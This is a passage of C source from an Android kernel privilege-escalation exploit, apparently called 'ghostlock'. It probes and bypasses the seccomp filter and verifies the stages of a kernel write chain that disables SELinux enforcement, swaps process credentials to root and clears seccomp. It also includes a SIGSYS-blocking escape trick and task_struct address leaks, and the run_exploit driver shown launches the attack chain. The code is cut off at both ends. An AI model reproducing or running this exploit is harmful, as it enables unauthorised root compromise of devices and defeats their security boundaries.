    pr_info("W3 beacon line after 1s: %s\n", raw);
    if (l_ok == 1)
      pr_info("  -> leader uid=%d seccomp=%d: W3 is NOT in effect on the task "
              "we write\n", l_uid, l_seccomp);
  } else {
    pr_info("W3 beacon: no readable beacon file at %s\n", path);
  }
  return 0;
}

static int verify_seccomp_probe_stage(void *context) {
  struct w2_stage_context *stage = context;
  if (write(stage->pipes->cmd_w, "F", 1) != 1) return 0;

  uint32_t code = 0;
  if (pipe_read_bounded(stage->pipes->uid_r, &code, sizeof(code), 3000) !=
      (int)sizeof(code)) {
    return 0;
  }
  pr_info("seccomp finit_module probe = 0x%x\n", code);
  /* SIGSYS (0xfffffffd) = filter kills; EPERM/ENOSYS = its RET_ERRNO actions.
   * With init_cred + permissive SELinux a real probe fails with a normal
   * errno instead. */
  if (code == 0xfffffffd || code == 0xfffffffe || code == 0xffffffff ||
      code == 1 || code == 38) {
    return 0;
  }
  pr_success("child seccomp filter bypassed (finit_module errno=%u)\n", code);
  return 1;
}

static int verify_leaf_dir_stage(void *context) {
  struct w3_stage_context *stage = context;
  /* THE ANSWER COMES FROM THE BEACON, NOT THE COMMAND PIPE.
   *
   * This probe used to send 'M' down pipes->cmd_w and read a report back.  That
   * cannot work in the app-domain flow: W3 only ever runs AFTER a successful W2,
   * and from that moment the child is inside child_root_payload() with its own
   * loop -- the 'M' handler in child_main is not serviced any more.  So the read
   * timed out (3 s), retry_write_stage burned its attempts, and the caller
   * printed
   *     W3 leaf direction probe failed; not writing blind
   * and ABANDONED the W3 attempt -- deterministically, every time (the same
   * structural bug the seccomp probe had, fixed in gl181 by moving the verdict
   * into the child-written beacon).
   *
   * The beacon already carries the LEADER's comm, which is exactly what this
   * probe needs: the W3-0 write zeroes 8 bytes at child_task+COMM_OFF (or at
   * +8, depending on the leaf arm's csel), so the child's own comm reports the
   * landing side -- len==8 means the store hit comm[8..15] (landed on
   * [target+8]), len==0 means it hit comm[0..7] (landed on [target]). */
  const char *path = beacon_path();
  if (!path) return 0;
  char last[320];
  last[0] = 0;
  for (int i = 0; i < 20; i++) {          /* up to ~1 s */
    FILE *f = fopen(path, "re");
    if (f) {
      if (fgets(last, sizeof last, f)) {
        char *nl = strchr(last, '\n');
        if (nl) *nl = 0;
      }
      fclose(f);
    }
    char *p = strstr(last, "comm=[");
    if (p) {
      char *q = p + 6;
      size_t len = 0;
      while (q[len] && q[len] != ']' ) len++;
      if (len == 8) {
        stage->leaf_to_target8 = 1;
        pr_info("leaf dir probe (beacon): lead_comm len=%zu -> leaf=1 write "
                "lands on [target+8]\n", len);
        return 1;
      }
      if (len == 0) {
        stage->leaf_to_target8 = 0;
        pr_info("leaf dir probe (beacon): lead_comm len=%zu -> leaf=1 write "
                "lands on [target]\n", len);
        return 1;
      }
      /* Some other length: the child's comm was already a different shape (the
       * payload names its leaf threads "ghostleaf_01234", 16 chars), so this is
       * the "untouched" case, not an ambiguity -- report and let the stage
       * retry rather than guessing a side. */
      pr_warning("leaf dir probe (beacon): lead_comm=[%.*s] len=%zu (untouched "
                 "or unexpected)\n", (int)(len > 20 ? 20 : len), q, len);
      return 0;
    }
    usleep(50000);
  }
  pr_warning("leaf dir probe (beacon): no readable beacon at %s\n", path);
  return 0;
}

/* how many times to re-sample /sys/fs/selinux/enforce after the write lands
 * before --w1-only declares the stage stable */
#define W1_HOLD_SAMPLES 5

/* ---- seccomp probe --------------------------------------------------------
 * Answers one question: sitting in a real untrusted_app process (Seccomp: 2,
 * one filter), which of the syscalls Magica needs are actually reachable?
 *
 * The distinction that matters is EPERM vs SIGSYS:
 *   EPERM  -> seccomp let the call through, the kernel refused it on creds.
 *             Magica can fix that (it supplies CAP_SETUID).
 *   SIGSYS -> the filter killed it.  No amount of capability helps.
 *
 * Why this is worth measuring instead of assuming: AOSP caches
 *   g_is_security_enforced = security_getenforce()   (Zygote.nativeSecurityInit)
 * once at zygote start, and SetUpSeccompFilter() returns early when it is 0 --
 * so on a permissive boot NO app gets a filter at all.  Our W1 flips enforcing
 * at runtime, long after zygote snapshotted it, so W1 alone does not disable
 * seccomp on this boot; zygote has to be restarted while enforce == 0.
 * ------------------------------------------------------------------------ */
#include <sys/prctl.h>
#include <sys/ptrace.h>
#include <setjmp.h>
#include <linux/filter.h>
#include <linux/seccomp.h>
#ifndef SECCOMP_RET_ALLOW
#define SECCOMP_RET_ALLOW 0x7fff0000U
#endif
#ifndef PR_SET_NO_NEW_PRIVS
#define PR_SET_NO_NEW_PRIVS 38
#endif
#ifndef PR_SET_SECCOMP
#define PR_SET_SECCOMP 22
#endif
#ifndef SECCOMP_MODE_DISABLED
#define SECCOMP_MODE_DISABLED 0
#endif
#ifndef SECCOMP_MODE_FILTER
/* 2, not 1: linux/seccomp.h has DISABLED=0, STRICT=1, FILTER=2.  The first
 * fallback here said 1, so the gidprobe line labelled "SECCOMP,FILTER" actually
 * exercised STRICT.  (The DISABLED=0 probe -- the one that answers "can this
 * process take its own filter off?" -- was unaffected and stands.) */
#define SECCOMP_MODE_FILTER 2
#endif
#ifndef SYS_capget
#define SYS_capget 90
#endif
#ifndef SYS_capset
#define SYS_capset 91
#endif

struct gl_cap_hdr { unsigned int version; int pid; };
struct gl_cap_dat { unsigned int effective, permitted, inheritable; };

static volatile sig_atomic_t probe_got_sigsys;
static sigjmp_buf probe_jmp;

static void probe_sigsys_handler(int sig) {
  if (sig != SIGSYS) return;
  probe_got_sigsys = 1;
  siglongjmp(probe_jmp, 1);
}

/* returns 0 normally, or 1 when the filter sent SIGSYS */
#define PROBE(label, call)                                                     \
  do {                                                                         \
    probe_got_sigsys = 0;                                                      \
    if (sigsetjmp(probe_jmp, 1) == 0) {                                        \
      int _r = (int)(call);                                                    \
      int _e = errno;                                                          \
      pr_info("  %-22s ret=%-4d errno=%-3d (%s)\n", (label), _r, _e,           \
              _e ? strerror(_e) : "ok");                                       \
    } else {                                                                   \
      pr_info("  %-22s *** SIGSYS: BLOCKED BY SECCOMP ***\n", (label));        \
    }                                                                          \
  } while (0)

/* ---------------------------------------------------------------------------
 * GHOSTLOCK_FAKE_SECCOMP=1 -- a W3 testbed for flows that have no filter.
 *
 * W3 (clear the child's seccomp filter) is the one stage the shell/adb flow can
 * never exercise: process_has_seccomp() reads THIS process's own
 * /proc/self/status, sees Seccomp: 0 and skips the stage ("no app seccomp filter
 * (adb/shell flow); skipping W3").  Every archived run says exactly that, so the
 * port's entire W3 evidence is one line -- 2026-10-03: W3 routed 12/12 while the
 * child's own beacon still reported seccomp=2 -- and the fix written for it
 * (GHOSTLOCK_W3_MODE_VALUE=0x100000000) was exercised once in the whole history
 * of the tree (65 archived uses of =0, exactly 1 of =0x100000000).
 *
 * Installing our OWN filter makes the shell flow look like the app flow to the
 * only thing that matters -- the W3 gate, and the mode/filter_count fields it
 * writes -- while keeping W1/W2 in the regime where they actually land.
 *
 * The filter is `return SECCOMP_RET_ALLOW` for every syscall: it blocks nothing,
 * but it IS a filter, so /proc/self/status reports Seccomp: 2 and every forked
 * child inherits it.  That is precisely the state W3 exists to undo, and the
 * success criterion is the app flow's own: the child's beacon must report
 * seccomp=0.
 *
 * An INSTRUMENT, not a fix: it answers "does the W3 kernel write land?" without
 * needing the app domain, and therefore without needing AFU.
 * ------------------------------------------------------------------------- */
static void install_fake_seccomp_filter(void) {
  struct sock_filter allow[] = {
      BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_ALLOW),
  };
  struct sock_fprog prog = {
      .len = (unsigned short)(sizeof allow / sizeof allow[0]),
      .filter = allow,
  };
  if (prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0) != 0) {
    pr_warning("fake seccomp: PR_SET_NO_NEW_PRIVS: %m\n");
    return;
  }
  if (prctl(PR_SET_SECCOMP, SECCOMP_MODE_FILTER, &prog) != 0) {
    pr_warning("fake seccomp: PR_SET_SECCOMP(FILTER): %m\n");
    return;
  }
  FILE *f = fopen("/proc/self/status", "r");
  char line[256];
  int seccomp = -1;
  if (f) {
    while (fgets(line, sizeof line, f)) {
      if (strncmp(line, "Seccomp:", 8) == 0) {
        seccomp = atoi(line + 8);
        break;
      }
    }
    fclose(f);
  }
  pr_success("fake seccomp: installed (blocks nothing) -> Seccomp: %d -- the W3 "
             "stage will now run in this flow\n", seccomp);
}

static void seccomp_probe(void) {
  pr_info("[*] === seccomp probe ===\n");

  FILE *f = fopen("/proc/self/status", "re");
  if (f) {
    char line[256];
    while (fgets(line, sizeof(line), f)) {
      if (!strncmp(line, "Seccomp", 7) || !strncmp(line, "NoNewPrivs", 10) ||
          !strncmp(line, "CapInh", 6) || !strncmp(line, "CapPrm", 6) ||
          !strncmp(line, "CapEff", 6) || !strncmp(line, "CapBnd", 6) ||
          !strncmp(line, "Uid", 3)) {
        pr_info("  %.*s", (int)strcspn(line, "\n"), line);
      }
    }
    fclose(f);
  }

  struct sigaction sa;
  memset(&sa, 0, sizeof(sa));
  sa.sa_handler = probe_sigsys_handler;
  sigemptyset(&sa.sa_mask);
  sa.sa_flags = SA_NODEFER;
  sigaction(SIGSYS, &sa, NULL);
  pr_info("  SIGSYS handler installed (a hit below = filtered)\n");

  struct gl_cap_hdr hdr;
  struct gl_cap_dat dat;
  memset(&hdr, 0, sizeof(hdr));
  memset(&dat, 0, sizeof(dat));
  hdr.version = 0x20080522; /* _LINUX_CAPABILITY_VERSION_3 */
  hdr.pid = 0;

  PROBE("capget", syscall(SYS_capget, &hdr, &dat));
  pr_info("     cap eff=%08x prm=%08x inh=%08x\n", dat.effective,
          dat.permitted, dat.inheritable);
  PROBE("capset(no-op)", syscall(SYS_capset, &hdr, &dat));
  PROBE("setresuid(0,0,0)", setresuid(0, 0, 0));   /* Magica's escalation */
  PROBE("setresgid(0,0,0)", setresgid(0, 0, 0));
  PROBE("setresuid(-1...)", setresuid((uid_t)-1, (uid_t)-1, (uid_t)-1));
  PROBE("prctl(NO_NEW_PRIVS)", prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0));
  PROBE("prctl(SECCOMP,DISABLED)",
        prctl(PR_SET_SECCOMP, SECCOMP_MODE_DISABLED, 0, 0, 0));
  PROBE("ptrace(TRACEME)", ptrace(PTRACE_TRACEME, 0, 0, 0)); /* control */
  pr_info("[*] === seccomp probe done ===\n");
}

/* ---- gid probe --------------------------------------------------------------
 * Which "set the gid" syscall does the app-domain seccomp filter actually allow?
 *
 * The app-domain chain currently dies like this (measured 2026-10-03 13:24/13:28):
 *     waited 11700ms for the cred pair (cred/real_cred now match)
 *     [!] SIGSYS: syscall 159 blocked by the seccomp filter; skipping it
 *     [!] SIGSYS: syscall 149 blocked by the seccomp filter; skipping it
 *     [-] payload could not normalise creds: uid=0 gid=978702224
 * i.e. the W2 store lands uid but not gid, and the userspace fixup cannot run
 * because setresgid(149) and setgroups(159) are TRAPPED.  Before redesigning
 * anything, find out whether some other setter is allowed -- setregid(143),
 * setgid(144) or setfsgid(152) would each be a one-line fix, and nothing in the
 * tree has ever probed for them.
 *
 * Touches no kernel state and returns from the same early gate as
 * --seccomp-probe, i.e. before write_root_script() and before W1. */
static volatile int g_probe_trapped;
static volatile int g_probe_syscall;

static void gl_probe_sigsys_handler(int sig, siginfo_t *info, void *uc) {
  (void)sig; (void)uc;
  g_probe_trapped = 1;
  g_probe_syscall = info ? (int)info->si_syscall : -1;
}

static void probe_one(const char *name, long nr, long a1, long a2, long a3) {
  g_probe_trapped = 0;
  g_probe_syscall = -1;
  errno = 0;
  long rc = syscall(nr, a1, a2, a3);
  int e = errno;
  if (g_probe_trapped)
    pr_warning("gidprobe: %-10s nr=%3ld  TRAPPED by seccomp (si_syscall=%d)\n",
               name, nr, g_probe_syscall);
  else if (rc == 0)
    pr_success("gidprobe: %-10s nr=%3ld  ALLOWED, rc=0 (call had effect)\n", name, nr);
  else
    pr_info("gidprobe: %-10s nr=%3ld  ALLOWED, rc=%ld errno=%d (%s)\n",
            name, nr, rc, e, strerror(e));
}

/* prctl is one syscall, so the trapping is done at the *option* level by the
 * filter's BPF.  Probe the options that could take the filter off again: if
 * PR_SET_SECCOMP/DISABLED is merely EPERM now (uid 10089, CapEff=0) and not
 * TRAPPED, then after the W2 cred swap brings init_cred's full capability set
 * the SAME call would succeed -- a pure-userspace way out of the filter, which
 * would make the whole gid problem disappear. */
static void probe_prctl(const char *name, long opt, long a2, long a3) {
  g_probe_trapped = 0;
  g_probe_syscall = -1;
  errno = 0;
  long rc = syscall(__NR_prctl, opt, a2, a3, 0, 0);
  int e = errno;
  if (g_probe_trapped)
    pr_warning("gidprobe: %-16s TRAPPED by seccomp (si_syscall=%d)\n", name, g_probe_syscall);
  else
    pr_info("gidprobe: %-16s ALLOWED, rc=%ld errno=%d (%s)%s\n",
            name, rc, e, strerror(e),
            (rc != 0 && e == EPERM) ? "  <- allowed, only lacking capability" : "");
}

static void gid_probe(void) {
  struct sigaction sa;
  memset(&sa, 0, sizeof(sa));
  sa.sa_sigaction = gl_probe_sigsys_handler;
  sa.sa_flags = SA_SIGINFO;
  sigemptyset(&sa.sa_mask);
  sigaction(SIGSYS, &sa, NULL);

  pr_info("[*] === gid probe (no kernel writes) uid=%d gid=%d euid=%d egid=%d ===\n",
          (int)getuid(), (int)getgid(), (int)geteuid(), (int)getegid());
  probe_one("setregid",  __NR_setregid,  0, 0, 0);
  probe_one("setgid",    __NR_setgid,    0, 0, 0);
  probe_one("setresgid", __NR_setresgid, 0, 0, 0);
  probe_one("setfsgid",  __NR_setfsgid,  0, 0, 0);
  probe_one("setgroups", __NR_setgroups, 0, 0, 0);
  probe_one("setreuid",  __NR_setreuid,  0, 0, 0);
  probe_one("setuid",    __NR_setuid,    0, 0, 0);
  probe_one("setresuid", __NR_setresuid, 0, 0, 0);
  /* The way OUT of the filter, if any exists. */
  probe_prctl("prctl(NO_NEW_PRIVS,1)", PR_SET_NO_NEW_PRIVS, 1, 0);
  probe_prctl("prctl(SECCOMP,DISABLED)", PR_SET_SECCOMP, SECCOMP_MODE_DISABLED, 0);
  probe_prctl("prctl(SECCOMP,FILTER)", PR_SET_SECCOMP, SECCOMP_MODE_FILTER, 0);
  pr_info("gidprobe: after probe uid=%d gid=%d\n", (int)getuid(), (int)getgid());
  pr_info("[*] === gid probe done ===\n");
}

/* --sigsysexec: can an exec'd image survive this app's seccomp filter WITHOUT
 * the W3 kernel write?
 *
 * Why this matters: W3 is the only stage that clears TIF_SECCOMP + seccomp.mode
 * on the rooted child, so that the root script -> $HOME_DIR/magisk (shim) ->
 * magiskpolicy -> magisk --daemon subtree runs unfiltered.  Its route is also
 * the one that keeps panicking in this domain (rt_mutex_adjust_prio_chain, see
 * round106/108/109), and because `adb shell` has no filter at all, W3 has never
 * once completed on this device.
 *
 * The escape hatch tested here: a SECCOMP_RET_TRAP filter does not kill a task
 * whose SIGSYS is *blocked* or *ignored* -- the syscall returns ENOSYS instead
 * -- and while execve() resets signal *dispositions*, it preserves the signal
 * *mask*.  So blocking SIGSYS in the parent may be enough for the whole exec'd
 * subtree (sh, magiskpolicy, magiskd) to run without W3 at all.
 *
 * Zero kernel writes, no ignition: this only pokes at its own process. */
static void sigsys_exec_probe(void) {
  sigset_t set, now;
  sigemptyset(&set);
  sigaddset(&set, SIGSYS);
  int r = sigprocmask(SIG_BLOCK, &set, NULL);

  struct sigaction sa;
  memset(&sa, 0, sizeof(sa));
  sa.sa_handler = SIG_IGN;
  sigemptyset(&sa.sa_mask);
  (void)sigaction(SIGSYS, &sa, NULL);

  sigemptyset(&now);
  (void)sigprocmask(SIG_BLOCK, NULL, &now);

  pr_info("[*] === sigsysexec probe (no kernel writes) uid=%d ===\n", (int)getuid());
  pr_info("[*] sigprocmask(SIG_BLOCK,SIGSYS) rc=%d blocked=%d; SIG_IGN installed\n",
          r, sigismember(&now, SIGSYS));

  /* 1. In-process: with the signal blocked, do the trapped setters now return
   *    ENOSYS instead of raising SIGSYS?  (Reuse probe_one, but leave blocking
   *    in force so the handler cannot run.) */
  {
    struct sigaction keep;
    memset(&keep, 0, sizeof(keep));
    keep.sa_sigaction = gl_probe_sigsys_handler;
    keep.sa_flags = SA_SIGINFO;
    sigemptyset(&keep.sa_mask);
    (void)sigaction(SIGSYS, &keep, NULL);
    probe_one("setresgid", __NR_setresgid, 0, 0, 0);
    probe_one("setgroups", __NR_setgroups, 0, 0, 0);
    probe_one("setresuid", __NR_setresuid, 0, 0, 0);
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = SIG_IGN;
    sigemptyset(&sa.sa_mask);
    (void)sigaction(SIGSYS, &sa, NULL);
  }

  /* 2. Decisive: a FRESH image.  execve resets the *disposition* but not the
   *    *mask*, so re-exec ourselves into --gidprobe, which deliberately drives
   *    every trapped setter.  TRAPPED there means the mask did not survive;
   *    "ALLOWED rc=-1 errno=38 (ENOSYS)" means it did. */
  {
    pid_t p = fork();
    if (p == 0) {
      execl("/proc/self/exe", "ghostlock", "--gidprobe", (char *)NULL);
      pr_error("sigsysexec: exec self failed errno=%d (%s)\n", errno, strerror(errno));
      _exit(127);
    }
    int st = 0;
    if (p > 0) while (waitpid(p, &st, 0) < 0 && errno == EINTR) { }
    pr_info("[*] sigsysexec: fresh --gidprobe status=%d exit=%d sig=%d\n",
            st, WIFEXITED(st) ? WEXITSTATUS(st) : -1,
            WIFSIGNALED(st) ? WTERMSIG(st) : 0);
  }

  /* 3. Faithful: the real target of the exercise -- /system/bin/sh, the first
   *    thing the root script execs. */
  {
    pid_t p = fork();
    if (p == 0) {
      execl("/system/bin/sh", "sh", "-c",
            "echo SH-SURVIVED-VIA-EXEC; id; setgroups 0 2>&1 || true",
            (char *)NULL);
      _exit(127);
    }
    int st = 0;
    if (p > 0) while (waitpid(p, &st, 0) < 0 && errno == EINTR) { }
    pr_info("[*] sigsysexec: /system/bin/sh status=%d exit=%d sig=%d\n",
            st, WIFEXITED(st) ? WEXITSTATUS(st) : -1,
            WIFSIGNALED(st) ? WTERMSIG(st) : 0);
  }

  pr_info("[*] === sigsysexec probe done ===\n");
  log_sync();
}

/* ---------------------------------------------------------------------------
 * Runtime knob registry + --env-dump + GHOSTLOCK_RECIPE
 *
 * round112: this payload reads 60 GHOSTLOCK_* variables, but `--help` listed 2
 * and docs/ listed none, so the whole tuning surface was tribal knowledge that
 * had to be re-archaeologised from the C source every session.  That is how the
 * one genuinely load-bearing value -- GHOSTLOCK_W2_SECOND=realcred, the
 * same-page second shot -- got silently lost when the app was rewritten, and
 * why a whole ignition was spent re-discovering it.
 *
 * The table is generated from the source by work/recipe/gen_knobs.py
 * (see work/recipe/knobs.tsv); re-run it after adding a knob.
 * ------------------------------------------------------------------------- */
/* 62 runtime knobs, generated from the source by work/recipe/gen_knobs.py */
static const char *g_knob_names[] = {
  "GHOSTLOCK_BALLOON_MB",
  "GHOSTLOCK_BALLOON_RELEASE",
  "GHOSTLOCK_CE",
  "GHOSTLOCK_CHILD_EXIT_SECS",
  "GHOSTLOCK_CONSUMER_CORE",
  "GHOSTLOCK_CORE",
  "GHOSTLOCK_DIAG",
  "GHOSTLOCK_FLUSH",
  "GHOSTLOCK_FORCE_W1",
  "GHOSTLOCK_HOME",
  "GHOSTLOCK_IDLE",
  "GHOSTLOCK_IDLE_CALM",
  "GHOSTLOCK_IDLE_MAXMS",
  "GHOSTLOCK_INIT_CRED_COPY",
  "GHOSTLOCK_INIT_PARITY",
  "GHOSTLOCK_KEEP_PERMISSIVE",
  "GHOSTLOCK_KSU_LOG",
  "GHOSTLOCK_LEAKS",
  "GHOSTLOCK_MAX_ATTEMPTS",
  "GHOSTLOCK_MCAST",
  "GHOSTLOCK_MCAST_ATTEMPTS",
  "GHOSTLOCK_MCAST_OFF",
  "GHOSTLOCK_MCAST_PROBE",
  "GHOSTLOCK_MCAST_RESTAMP",
  "GHOSTLOCK_FAKE_SECCOMP",
  "GHOSTLOCK_W3_MODE_VALUE",
  "GHOSTLOCK_W3_AIM_DELTA",
  "GHOSTLOCK_W3_MODE_ONLY",
  "GHOSTLOCK_WITNESS_GATE",
  "GHOSTLOCK_MCAST_SHAPE",
  "GHOSTLOCK_MCAST_STAMP",
  "GHOSTLOCK_MCAST_TRIPLE_OFF",
  "GHOSTLOCK_MOVRECLAIM",
  "GHOSTLOCK_NO_COLOR",
  "GHOSTLOCK_OWNER_POOL",
  "GHOSTLOCK_PAIRS",
  "GHOSTLOCK_PAIR_WAIT",
  "GHOSTLOCK_PAYLOAD_DELAY",
  "GHOSTLOCK_POST_ROUTE_SLEEP",
  "GHOSTLOCK_PRESTEAL",
  "GHOSTLOCK_PRESTEAL_HOLD",
  "GHOSTLOCK_PRESTEAL_PAIRS",
  "GHOSTLOCK_PSELECT_SHIFT",
  "GHOSTLOCK_PUBLISH_DIR",
  "GHOSTLOCK_ROOT_SOCK",
  "GHOSTLOCK_ROOT_WATCHDOG",
  "GHOSTLOCK_ROUTE",
  "GHOSTLOCK_SENDM",
  "GHOSTLOCK_SENDS",
  "GHOSTLOCK_SETTLE",
  "GHOSTLOCK_SETTLE_MAXMS",
  "GHOSTLOCK_SETTLE_MINMS",
  "GHOSTLOCK_SETTLE_QUIET",
  "GHOSTLOCK_SETTLE_WINDOW",
  "GHOSTLOCK_SKIP_W1",
  "GHOSTLOCK_SKIP_W2B",
  "GHOSTLOCK_SKIP_POST_W2",
  "GHOSTLOCK_SKIP_FINAL_EXEC",
  "GHOSTLOCK_LOCK_MM",
  "GHOSTLOCK_LOCK_INITMM",
  "GHOSTLOCK_WITNESS_GATE",
  "GHOSTLOCK_TASK_LEAK",
  "GHOSTLOCK_TCP_ATTEMPTS",
  "GHOSTLOCK_TCP_ROUTE",
  "GHOSTLOCK_TICK_LOG",
  "GHOSTLOCK_UID_BEACON",
  "GHOSTLOCK_W1_LEAF",
  "GHOSTLOCK_W1_TARGET",
  "GHOSTLOCK_W1_UPSTREAM_SHAPE",
  "GHOSTLOCK_W2_MODE",
  "GHOSTLOCK_W2_SECOND",
  "GHOSTLOCK_W2_SECOND_FRESH",
  "GHOSTLOCK_W2_TARGET",
  "GHOSTLOCK_W2_VALUE",
  NULL,
};

/* Merge a key=value recipe file into the environment.
 *
 * Called from main() before dispatch so --env-dump and the exploit both see it.
 * An ALREADY-SET variable wins: the file supplies defaults, the caller supplies
 * the decision.  That ordering is what lets a harness do
 *     GHOSTLOCK_RECIPE=work/recipe/dace-5.15.144.env ./gl --dry-run
 * while still allowing a one-off override on the command line. */
static void load_recipe_file(void) {
  const char *path = getenv("GHOSTLOCK_RECIPE");
  if (!path || !*path) return;
  FILE *fh = fopen(path, "r");
  if (!fh) {
    pr_warning("recipe: cannot open %s (%s)\n", path, strerror(errno));
    return;
  }
  char line[512];
  int applied = 0;
  while (fgets(line, sizeof(line), fh)) {
    char *hash = strchr(line, '#');
    if (hash) *hash = 0;
    char *p = line;
    while (*p == ' ' || *p == '\t') p++;
    char *eq = strchr(p, '=');
    if (!eq) continue;
    *eq = 0;
    char *k = p, *v = eq + 1;
    char *ke = k + strlen(k);
    while (ke > k && (ke[-1] == ' ' || ke[-1] == '\t')) *--ke = 0;
    while (*v == ' ' || *v == '\t') v++;
    char *ve = v + strlen(v);
    while (ve > v && (ve[-1] == ' ' || ve[-1] == '\t' ||
                      ve[-1] == '\r' || ve[-1] == '\n'))
      *--ve = 0;
    if (!*k) continue;
    if (getenv(k)) continue;   /* the caller's decision wins */
    setenv(k, v, 0);
    applied++;
  }
  fclose(fh);
  pr_info("recipe: merged %d default(s) from %s (already-set vars kept)\n",
          applied, path);
}

/* --env-dump: the whole tuning surface with effective values, and which of
 * them are still the payload's own defaults.  No kernel writes. */
static void env_dump(void) {
  const char *recipe = getenv("GHOSTLOCK_RECIPE");
  pr_info("[*] === env dump (no kernel writes) pid=%d ===\n", (int)getpid());
  pr_info("[*] recipe file: %s\n", (recipe && *recipe) ? recipe : "<unset>");
  int set = 0, total = 0;
  for (int i = 0; g_knob_names[i]; i++) {
    const char *v = getenv(g_knob_names[i]);
    total++;
    if (v) set++;
    if (v)
      pr_info("  %-30s = %s\n", g_knob_names[i], v);
    else
      pr_info("  %-30s   (unset -- payload default in force)\n", g_knob_names[i]);
  }
  pr_info("[*] %d/%d knobs set, %d left at payload defaults\n",
          set, total, total - set);
  pr_info("[*] registry with defaults+source lines: work/recipe/knobs.tsv\n");
  pr_info("[*] === env dump done ===\n");
  log_sync();
}

int run_exploit(int argc, char **argv) {
  /* Every pr_* goes to a redirected file, which libc makes fully buffered, so a
   * panic in the middle of the route silently discarded the consumer's own
   * "pre-setattr"/"setattr done" lines and left the route unattributable.
   * Unbuffered output costs a write per line and removes that blind spot. */
  setvbuf(stdout, NULL, _IONBF, 0);
  install_route_signal();
  if (argc > 1 && strcmp(argv[1], "--seccomp-probe") == 0) {
    seccomp_probe();
    return 0;
  }
  if (argc > 1 && strcmp(argv[1], "--env-dump") == 0) {
    env_dump();
    return 0;
  }
  if (argc > 1 && strcmp(argv[1], "--gidprobe") == 0) {
    gid_probe();
    return 0;
  }
  if (argc > 1 && strcmp(argv[1], "--sigsysexec") == 0) {
    sigsys_exec_probe();
    return 0;
  }
  /* Inherited by every fork below, so no child dies from a trapped syscall. */
  gl_install_sigsys_tolerance();
  /* GHOSTLOCK_FAKE_SECCOMP=1: install a permissive filter so that the W3 stage
   * runs in a flow that otherwise has none (see install_fake_seccomp_filter). */
  {
    const char *fs = getenv("GHOSTLOCK_FAKE_SECCOMP");
    if (fs && *fs && strcmp(fs, "0") != 0) install_fake_seccomp_filter();
  }
  /* Strict mode gate.  Anything that is not a known switch is rejected *before*
   * the first kernel write / before write_root_script().  Previously an unknown
   * argument silently ran the full chain (W1 -> W2 -> W3), which put the device
   * into an unrecoverable reboot from a typo. */
  if (argc > 1) {
    static const char *known[] = {"--dry-run", "--w1-only", "--spray-only",
                                  "--seccomp-probe", "--gidprobe", "--sigsysexec",
                                  "--env-dump",
                                  "--help", "-h", NULL};
    int ok = 0;
    for (int i = 0; known[i]; i++) {
      if (strcmp(argv[1], known[i]) == 0) { ok = 1; break; }
    }
    if (!ok) {
      pr_error("unknown argument '%s'; refusing to run the exploit chain\n"
               "usage: %s --dry-run | --spray-only | --w1-only | --help\n",
               argv[1], argc > 0 ? argv[0] : "ghostlock");
      return 2;
    }
    if (strcmp(argv[1], "--help") == 0 || strcmp(argv[1], "-h") == 0) {
      pr_info("ghostlock dace port\n"
              "  --dry-run      offsets/geometry only, no kernel writes\n"
              "  --spray-only   reclaim rehearsal, stops before the PI route\n"
              "  --w1-only      W1 (SELinux) only -- stops before W2/W3\n"
              "  --gidprobe     which set-gid syscalls the seccomp filter allows\n"
              "  --env-dump     every GHOSTLOCK_* knob, its value, and its source\n"
              "  --sigsysexec   can a blocked SIGSYS let exec'd programs survive\n"
              "  --help         this text\n"
              "env: GHOSTLOCK_RECIPE=<file>  merge key=value defaults (caller wins)\n"
              "env: GHOSTLOCK_W1_TARGET=<hex>  store elsewhere (harmless probe)\n"
              "     GHOSTLOCK_W1_LEAF=0         use the old rb_erase arm\n");
      return 0;
    }
  }
  int dry_run = argc > 1 && strcmp(argv[1], "--dry-run") == 0;
  int w1_only = argc > 1 && strcmp(argv[1], "--w1-only") == 0;
  int spray_only = argc > 1 && strcmp(argv[1], "--spray-only") == 0;
  {
    const char *d = getenv("GHOSTLOCK_DIAG");
    g_diag = (d && *d) ? atoi(d) : 0;
    /* --spray-only exists to watch the reclaim, so force the per-send view. */
    if (spray_only && g_diag < 2) {
      g_diag = 2;
    }
  }
  disable_rseq_for_thread();
  set_unbuffer();
  gl_install_fault_handler();
  signal(SIGPIPE, SIG_IGN);
  set_limit();
  reserve_standard_io();
  init_cpu_config();
  init_runtime_paths();

  /* Wait for the machine to settle BEFORE anything else.
   *
   * Called here, ahead of the first spray and of the task leak, because the
   * whole point is to time the entire run -- not just the free->reclaim window
   * -- to a quiet machine.  While the watch is unlocked it allocates thousands
   * of pages a second (measured ~3200 pages/s vs 0-32 at BFU) and that is what
   * takes our reclaimed page away; at AFU the prepare lands on attempt 1 and the
   * walk then reads a page that is no longer ours.
   *
   * Opt-in: GHOSTLOCK_SETTLE=1, cap GHOSTLOCK_SETTLE_MAXMS (default 600000). */
  settle_gate();

  /* Leak the address of the task_struct running this process before any write
   * is attempted.  It costs ~0.5 s and nothing else in the run depends on it;
   * the W1 forged waiter uses it as its own task field so that the
   * wake_up_state()/put_task_struct() pair inside remove_waiter() acts on a
   * task that is actually on a runqueue rather than on the static init_task,
   * which has never been scheduled and wakes the scheduler into a state it
   * does not expect. */
  /* Off by default.  Upstream's Write-1-only build drops perf_find_task
   * entirely and lets the forged waiter point at init_task; swapping in a
   * leaked *running* task changes what remove_waiter() hands to
   * wake_up_state()/put_task_struct() without addressing the actual W1
   * failure, and the round-20 A/B run showed it made no difference.
   * GHOSTLOCK_TASK_LEAK=1 restores the leak for experiments. */
  {
    const char *want = getenv("GHOSTLOCK_TASK_LEAK");
    if (want && *want && strcmp(want, "0") != 0) {
      /* perf_find_task() computes SLIDE_INIT_TASK (its init_task+/-512MB
       * pre-filter), which goes through active_offsets->kernel_phys_load.
       * active_offsets is still NULL this early -- select_offsets() runs
       * further down -- so the leak segfaulted at NULL+0x18 on every run.
       * Measured 2026-10-05 (shell domain, canonical recipe): SIGSEGV
       * pc=perf_find_task+0x210 addr=0x18, and neither `kernel:` nor
       * `offsets matched:` had been printed.  Same signature the owner-pool
       * comment below records for gl_dace98/99, from this second call site.
       * Select offsets first; the later `if (!active_offsets ...)` then
       * short-circuits. */
      if (!active_offsets && select_offsets() < 0) return 1;
      uintptr_t t = perf_find_task();
      if (t) {
        g_leaked_current = t;
        pr_info("leaked current task_struct 0x%016zx (for the forged waiter)\n",
                t);
      } else {
